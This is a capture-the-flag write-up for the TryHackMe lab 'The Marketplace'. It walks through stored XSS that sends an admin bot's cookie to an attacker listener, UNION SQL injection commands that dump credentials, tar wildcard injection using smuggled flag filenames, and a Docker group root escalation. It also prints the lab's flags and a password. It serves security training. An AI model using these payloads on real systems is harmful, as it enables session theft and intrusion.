---
tags:
  - CTF
  - TryHackMe
  - writeup
  - stored-xss
  - cookie-theft
  - sqli
  - union-injection
  - tar-wildcard
  - docker-privesc
  - jwt
  - nodejs
difficulty: Medium
platform: TryHackMe
date: 2026-05-06
status: Pwned ✅
flags:
  flag1: THM{c37a63895910e478f28669b048c348d5}
  user: THM{c3648ee7af1369676e3e4b15da6dc0b4}
  root: THM{d4f76179c80c0dcf46e0f8e43c9abd62}
---

# The Marketplace — TryHackMe

---

## Summary

The Marketplace is a Node.js/Express web application with user-created listings and an admin review feature. A stored XSS vulnerability in listing creation allows cookie theft from an admin bot that reviews reported listings, yielding an admin JWT. The admin panel's user lookup is vulnerable to SQL injection via the `?user=` query parameter, which leaks bcrypt hashes and, more critically, plaintext SSH credentials stored in the messages table. SSH access as `jake` leads to a `sudo` misconfiguration allowing execution of a tar backup script as `michael` with a wildcard glob, enabling tar checkpoint injection. Michael's membership in the `docker` group provides a trivial path to root via host filesystem mounting.

---

## Flags

| Flag | Value |
|------|-------|
| Flag 1 | `THM{c37a63895910e478f28669b048c348d5}` |
| User flag | `THM{c3648ee7af1369676e3e4b15da6dc0b4}` |
| Root flag | `THM{d4f76179c80c0dcf46e0f8e43c9abd62}` |

---

## Enumeration

Add the target to `/etc/hosts`:

```bash
echo "<IP> marketplace.thm" | sudo tee -a /etc/hosts
```

Initial nmap scan:

```bash
nmap -sV -sC -p- --min-rate 5000 <IP>
# 22/tcp    - SSH (OpenSSH 7.6p1 Ubuntu)
# 80/tcp    - HTTP (nginx 1.19.2)
# 32768/tcp - HTTP (Node.js Express)
# robots.txt disallows /admin on both web ports
```

Web recon on port 80 reveals a marketplace application with signup/login, listing creation, and two existing users: `michael` and `jake`. Port 32768 serves the same application.

```bash
curl http://<IP>/
# Two existing listings: "Dell Laptop" by michael, "A cactus" by jake
# Navigation: Home, Log in, Sign up

curl http://<IP>/signup/
# Simple POST form with username/password fields
```

---

## Step 1 — Account Registration and Feature Discovery

Register a new account and log in to explore authenticated functionality.

```bash
curl -X POST http://<IP>/signup -d "username=hacker&password=hacker" -v
# Follow redirect, grab JWT token from Set-Cookie header
```

Authenticated users can create new listings, view existing listings, send messages, and critically, **report listings to an admin** for review. The report feature implies an admin bot visits reported listings, which is the XSS trigger.

> [!note] **Admin Bot = XSS Gold**
> Any time a web app has a "report to admin" feature, it signals that an automated process (bot) visits the reported content. If you can inject JavaScript into that content, the bot executes it in an admin session context.

---

## Step 2 — Stored XSS to Admin Cookie Theft

Stand up a listener to catch exfiltrated cookies:

```bash
python3 -m http.server 8888
```

Create a new listing with an XSS payload in the title or description using an `<img>` tag to avoid self-redirecting:

```html
<img src=x onerror="fetch('http://<YOUR_IP>:8888/steal?c='+document.cookie)">
```

After creating the listing, click the **Report** button on the listing page. The admin bot visits the listing, triggers the XSS, and sends its cookie to the listener.

```
# Listener output - admin bot's JWT:
GET /steal?c=token=eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VySWQiOjIsInVzZXJuYW1lIjoibWljaGFlbCIsImFkbWluIjp0cnVlLCJpYXQiOjE3NzgxMjU0NDF9.hwf4NlRj36bAfedjgYas7qXc3NJr5tU8Hp0d7jsisAU
```

The JWT decodes to `userId: 2`, `username: michael`, `admin: true`.

> [!tip] **Use img/fetch Instead of document.location for XSS**
> A `document.location` redirect payload will fire on your own browser first when you view the listing, redirecting you away. Use `<img onerror=fetch(...)>` or `new Image().src` instead. The page renders normally for you while silently exfiltrating cookies in the background.

> [!warning] **Filter Your Own Cookie Hits**
> Your listener will receive your own cookie first (when you view the listing) and the admin bot's cookie second. The admin token will have `admin: true` in the JWT payload. Ignore the first hit.

---

## Step 3 — Admin Panel Access (Flag 1)

Swap the session cookie in the browser (DevTools → Storage → Cookies) with the admin JWT, then navigate to `/admin`.

The admin panel displays a user listing with all registered users and reveals Flag 1 via an obfuscated JavaScript snippet in the page source.

**Flag 1:** `THM{c37a63895910e478f28669b048c348d5}`

---

## Step 4 — SQL Injection via Admin User Lookup

The admin panel links to user details via the `?user=` query parameter. Test for SQL injection:

```bash
# Confirm UNION injection with 4 columns
curl -b "token=<ADMIN_JWT>" "http://<IP>/admin?user=0%20UNION%20SELECT%201,2,3,4"
```

Enumerate the database:

```bash
# List tables
curl -b "token=<ADMIN_JWT>" \
  "http://<IP>/admin?user=0%20UNION%20SELECT%20group_concat(table_name),2,3,4%20FROM%20information_schema.tables%20WHERE%20table_schema=database()"
# Result: items,messages,users
```

```bash
# Dump users table columns
curl -b "token=<ADMIN_JWT>" \
  "http://<IP>/admin?user=0%20UNION%20SELECT%20group_concat(column_name),2,3,4%20FROM%20information_schema.columns%20WHERE%20table_name=%27users%27"
# Result: id,isAdministrator,password,username
```

```bash
# Dump credentials
curl -b "token=<ADMIN_JWT>" \
  "http://<IP>/admin?user=0%20UNION%20SELECT%20group_concat(username,0x3a,password),2,3,4%20FROM%20users"
# Result: bcrypt hashes for system, michael, jake, hacker
```

Bcrypt hashes are slow to crack. Check the messages table instead:

```bash
# Dump messages table columns
curl -b "token=<ADMIN_JWT>" \
  "http://<IP>/admin?user=0%20UNION%20SELECT%20group_concat(column_name),2,3,4%20FROM%20information_schema.columns%20WHERE%20table_name=%27messages%27"
# Result: id,is_read,message_content,user_from,user_to
```

```bash
# Dump all messages
curl -b "token=<ADMIN_JWT>" \
  "http://<IP>/admin?user=0%20UNION%20SELECT%20group_concat(id,0x7c,user_from,0x7c,user_to,0x7c,message_content%20SEPARATOR%200x0a),2,3,4%20FROM%20messages"
```

Message from `system` (user 1) to `jake` (user 3):

```
Your new password is: @b_ENXkGYUCAv3zJ
```

> [!important] **Always Check All Tables, Not Just Users**
> When you find SQLi, don't stop at the users table. Messages, logs, notes, and config tables often contain plaintext credentials, API keys, or other sensitive data that saves you from cracking hashes.

---

## Step 5 — SSH as Jake (Flag 2)

```bash
ssh jake@<IP>
# Password: @b_ENXkGYUCAv3zJ
```

```bash
cat ~/user.txt
# THM{c3648ee7af1369676e3e4b15da6dc0b4}
```

**Flag 2 (user.txt):** `THM{c3648ee7af1369676e3e4b15da6dc0b4}`

---

## Step 6 — Tar Wildcard Injection (jake → michael)

Check sudo privileges:

```bash
sudo -l
# (michael) NOPASSWD: /opt/backups/backup.sh
```

```bash
cat /opt/backups/backup.sh
#!/bin/bash
echo "Backing up files...";
tar cf /opt/backups/backup.tar *
```

The script uses a bare `*` glob. When bash expands `*`, filenames that look like tar flags are interpreted as arguments. This is the classic tar checkpoint injection.

```bash
cd /home/jake

# Fix the tar output file permissions (jake owns backup.tar)
rm -f /opt/backups/backup.tar
touch /opt/backups/backup.tar
chmod 777 /opt/backups/backup.tar

# Create a payload script
echo 'bash -i' > shell.sh
chmod +x shell.sh

# Create filenames that tar interprets as arguments
touch -- '--checkpoint=1'
touch -- '--checkpoint-action=exec=sh shell.sh'

# Execute as michael
sudo -u michael /opt/backups/backup.sh
```

This drops into a shell as michael.

> [!tip] **Tar Wildcard Injection Mechanics**
> When a script runs `tar cf archive.tar *`, bash expands `*` to all filenames in the directory. A file named `--checkpoint=1` becomes the tar flag `--checkpoint=1`, and `--checkpoint-action=exec=sh shell.sh` tells tar to execute `shell.sh` at every checkpoint. The shell runs as whoever tar is running as.

> [!warning] **Fix Output File Permissions First**
> If tar cannot write to its output file, it fails immediately before processing any checkpoints. If the backup tar file has wrong ownership, delete it and recreate it with open permissions before running the exploit.

---

## Step 7 — Docker Group Privilege Escalation (michael → root)

```bash
id
# uid=1002(michael) gid=1002(michael) groups=1002(michael),999(docker)
```

Membership in the `docker` group is equivalent to root. Mount the host filesystem into a container:

```bash
docker run -v /:/mnt --rm -it alpine chroot /mnt sh
```

```bash
cat /root/root.txt
# THM{d4f76179c80c0dcf46e0f8e43c9abd62}
```

**Flag 3 (root.txt):** `THM{d4f76179c80c0dcf46e0f8e43c9abd62}`

---

## Attack Chain Summary

```
Port 80 → Signup → Create listing with stored XSS
  → Report listing → Admin bot visits → JWT cookie exfiltrated
    → Swap cookie → /admin panel → Flag 1
      → SQLi via ?user= parameter → UNION SELECT (4 columns)
        → messages table → jake's SSH password in plaintext
          → SSH as jake → user.txt → Flag 2
            → sudo -u michael /opt/backups/backup.sh
              → tar wildcard injection (checkpoint exec)
                → Shell as michael → docker group member
                  → docker mount host root filesystem
                    → /root/root.txt → Flag 3
```

---

## Key Concepts

**Stored XSS with Admin Bot Trigger**

Stored XSS persists in the application (database, rendered page) and fires every time a user views the affected content. When combined with a "report to admin" feature, the XSS payload executes in the admin's browser context. This is powerful because the attacker doesn't need to trick the admin into clicking a link. The admin bot automatically visits reported content as part of its review workflow. The attack works because the application fails to sanitize user input before rendering it in HTML, and the admin bot's session cookie lacks the `HttpOnly` flag, allowing JavaScript to read it.

**UNION-Based SQL Injection**

UNION injection appends a second SELECT query to an existing one, allowing an attacker to read arbitrary data from the database. The key requirement is matching the column count of the original query. In this case, the `?user=` parameter was injected directly into a query without parameterization. The `0 UNION SELECT` pattern uses `0` (a non-existent ID) to ensure the original query returns no rows, so only the injected results display. Using `group_concat()` collapses multiple rows into a single string, which is useful when the application only renders one result row.

**Tar Wildcard Injection**

When a shell script uses `tar` with a glob like `*`, bash expands the wildcard into filenames before tar processes them. An attacker can create filenames that match tar's command-line flags. The `--checkpoint` flag causes tar to execute an action at regular intervals during archiving. Combined with `--checkpoint-action=exec=`, tar runs arbitrary commands. This is a well-documented privilege escalation vector that appears whenever a cron job or sudo-permitted script runs tar with wildcards in a user-writable directory.

**Docker Group Privilege Escalation**

Membership in the `docker` group grants the ability to run Docker containers, which includes mounting arbitrary host directories as volumes. By mounting `/` into a container and using `chroot`, the attacker gets an unrestricted root shell on the host filesystem. This is why Docker group membership is considered equivalent to root access. In production environments, Docker access should be restricted and audited, and rootless Docker or Podman should be considered as alternatives.

**JWT Cookie Theft via XSS**

JSON Web Tokens stored in cookies without the `HttpOnly` flag are accessible to JavaScript via `document.cookie`. Unlike server-side sessions where stealing a session ID only gets you a reference, JWTs are self-contained and carry the full authentication payload (user ID, admin status, expiry). The stolen JWT works independently of the original session, meaning the admin doesn't need to remain logged in for the attacker's token to be valid. Setting `HttpOnly` on the cookie would have completely prevented this attack vector.

---

## Tools

| Tool | Purpose |
|------|---------|
| `nmap` | Port scanning and service enumeration |
| `curl` | HTTP requests, cookie injection, SQLi exploitation |
| `python3 http.server` | Listener for XSS cookie exfiltration |
| `ssh` | Remote shell access with stolen credentials |
| `tar` | Exploited via wildcard injection for lateral movement |
| `docker` | Host filesystem mount for root access |

---

## Lessons Learned

1. **Always enumerate all database tables during SQLi, not just users.** The bcrypt hashes in the users table would have taken significant time to crack even on a 4090. The messages table contained plaintext SSH credentials that provided instant access. Every table is a potential goldmine.

2. **XSS payloads should be non-disruptive to the attacker's own session.** Using `document.location` for cookie exfiltration redirects the attacker's browser away from the page. An `<img onerror=fetch()>` or `new Image().src` payload fires silently without affecting page rendering, letting you confirm the listing was created properly before reporting it.

3. **Tar wildcard injection requires the archive output to be writable.** If tar cannot open its output file, it exits before processing any checkpoint actions. Always verify file permissions on the tar output before deploying checkpoint payloads. In this case, the existing backup.tar needed to be deleted and recreated with open permissions.

4. **Docker group membership is root.** Any user in the docker group can mount the host filesystem into a container and access everything as root. This should be a standard check in every Linux privesc enumeration. Run `id` immediately after landing a shell and look for docker, lxd, or lxc group memberships.

5. **robots.txt is a roadmap, not a barrier.** The `/admin` disallow entry in robots.txt confirmed the admin panel existed before any exploitation began. Always check robots.txt, sitemap.xml, and common directories early in enumeration.

---

*TryHackMe — The Marketplace | Pwned*
